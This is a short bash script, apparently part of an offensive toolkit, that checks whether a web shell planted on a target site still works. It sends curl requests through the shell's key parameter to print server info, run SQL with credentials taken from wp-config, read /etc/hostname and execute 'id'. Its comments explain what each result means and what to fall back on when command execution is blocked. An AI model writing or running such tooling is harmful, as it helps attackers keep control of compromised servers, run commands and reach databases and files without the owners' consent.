#!/bin/bash
# verify.sh — one-shot health matrix for a landed waf/ shell.
# usage: verify.sh <shell_url> <key> [cookie_jar]
#   <shell_url> e.g. https://target/cache.php   (loader, no ?p= tail)
# Prints: info | SQL ping | read test | exec test, each as "name: HTTP body-head".
set -u
URL=${1:?shell url}; KEY=${2:?key}; JAR=${3:-}
B="$URL?p=$KEY"
C=(-sk --max-time 15); [ -n "$JAR" ] && C+=(-b "$JAR")
hit() { # hit <label> <query-string>
  printf '%-10s ' "$1"
  curl "${C[@]}" "$B${2:-}" | head -c 160; echo
}
hit info    ""
hit sql     "&q=SELECT%201"
hit read    "&r=/etc/hostname"
hit exec    "&c=id"
# Interpretation:
#  info  -> prints version/uid/cwd          (loader alive)
#  sql   -> {"1":"1"}                       (mysqli up, wp-config parsed)
#  read  -> hostname                        (file read allowed)
#  exec  -> uid=... or [noexec]             (exec chain dead => rely on sql/read)
